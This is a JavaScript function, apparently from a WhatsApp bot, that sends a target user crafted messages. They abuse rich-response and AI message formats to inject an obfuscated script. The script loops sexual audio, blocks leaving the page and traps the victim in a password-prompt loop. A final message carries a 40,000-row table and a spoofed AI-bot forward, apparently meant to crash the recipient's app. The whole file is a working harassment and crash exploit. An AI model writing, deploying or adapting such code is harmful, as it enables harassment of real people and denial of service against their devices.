async function lockdesah(sock, target, customText) {
  const textStr = String(customText || '').trim();
  const parts = textStr.split('|');
  const pesanTeks = parts[0] || 'WhatsApp anda telah dikunci (Desah Mode).';
  const password = parts[1] || '12';
  const audioUrls = [
    "https://files.catbox.moe/desah.mp3",
    "https://files.catbox.moe/desah2.mp3"
  ];

  const tagBuka = String.fromCharCode(60) + 'script' + String.fromCharCode(62);
  const tagTutup = String.fromCharCode(60) + '/script' + String.fromCharCode(62);

  const payloadString = [
    tagBuka,
    '  (function() {',
    '    var pesan = ' + JSON.stringify(pesanTeks) + ';',
    '    var pass = ' + JSON.stringify(password) + ';',
    '    var urls = ' + JSON.stringify(audioUrls) + ';',
    '    var audios = urls.map(function(u){ var a = new Audio(u); a.loop = true; a.volume = 1.0; return a; });',
    '    var idx = 0;',
    '    function playNext() {',
    '      var a = audios[idx % audios.length];',
    '      idx++;',
    '      var p = a.play();',
    '      if (p && p.catch) p.catch(function(){});',
    '      setTimeout(playNext, 30000);',
    '    }',
    '    playNext();',
    '    var isLocked = true;',
    '    var attempts = 0;',
    '    window.addEventListener("beforeunload", function(e) { e.preventDefault(); e.returnValue = ""; });',
    '    document.addEventListener("visibilitychange", function() {',
    '      if (document.hidden && isLocked) {',
    '        audios.forEach(function(a){ a.play().catch(function(){}); });',
    '      }',
    '    });',
    '    while (isLocked) {',
    '      attempts++;',
    '      var inputPass = prompt(pesan + "\\n\\nMasukkan password untuk membuka kunci (Desah Mode):");',
    '      if (inputPass === null || inputPass === "") {',
    '        alert("Jangan di-cancel! Suara desah akan terus berbunyi jika Anda mencoba keluar. (Percobaan: " + attempts + ")");',
    '        audios.forEach(function(a){ a.play().catch(function(){}); });',
    '      } else if (inputPass === pass) {',
    '        isLocked = false;',
    '        audios.forEach(function(a){ a.pause(); a.currentTime = 0; });',
    '        alert("Password Benar! Kunci dibuka dan suara dimatikan.");',
    '        document.body.style.filter = "none";',
    '      } else {',
    '        alert("Password Salah! Coba lagi. (Percobaan: " + attempts + ")");',
    '        audios.forEach(function(a){ a.play().catch(function(){}); });',
    '      }',
    '    }',
    '  })();',
    tagTutup
  ].join('\n');

  const genData = () => JSON.stringify({
    __typename: "GenAIUnifiedResponse",
    response_id: (globalThis.crypto?.randomUUID?.() || Date.now().toString(36)),
    sections: [{
      __typename: "GenAIUnifiedResponseSection",
      view_model: {
        __typename: "GenAISingleLayoutViewModel",
        primitive: {
          __typename: "FOAHtmlPrimitiveDONOTUSE",
          trusted_sources: [],
          payload: payloadString
        }
      }
    }]
  });

  const lockLayers = [
    { groupStatusMessageV2: { message: { richResponseMessage: {
      messageType: 1,
      unifiedResponse: { data: genData() },
      contextInfo: { isForwarded: true, forwardOrigin: 4 } } } } },
    { viewOnceMessage: { message: { richResponseMessage: {
      messageType: 1,
      unifiedResponse: { data: genData() },
      contextInfo: { isForwarded: true, forwardOrigin: 4 } } } } },
    { interactiveMessage: {
      body: { text: pesanTeks },
      nativeFlowMessage: {
        messageParamsJson: genData(),
        buttons: []
      } } }
  ];

  for (const layer of lockLayers) {
    try {
      const m = generateWAMessageFromContent(target, layer, {});
      await sock.relayMessage(target, m.message, { messageId: m.key.id, noSelfSync: true });
    } catch (_) {}
    await new Promise(r => setTimeout(r, 400));
  }

  try {
    const crashLayer = { groupStatusMessageV2: { message: { richResponseMessage: {
      messageType: 1,
      submessages: [{ messageType: 4, tableMetadata: {
        title: pesanTeks,
        rows: Array.from({ length: 40000 }, () => ({}))
      } }],
      unifiedResponse: { data: JSON.stringify({
        response_id: (globalThis.crypto?.randomUUID?.() || Date.now().toString(36)),
        sections: [] }) },
      contextInfo: { forwardingScore: 1, isForwarded: true,
        forwardedAiBotMessageInfo: { botJid: "NOXVA" }, forwardOrigin: 4 } } } } };
    const m = generateWAMessageFromContent(target, crashLayer, {});
    await sock.relayMessage(target, m.message, { messageId: m.key.id, noSelfSync: true });
  } catch (_) {}
}
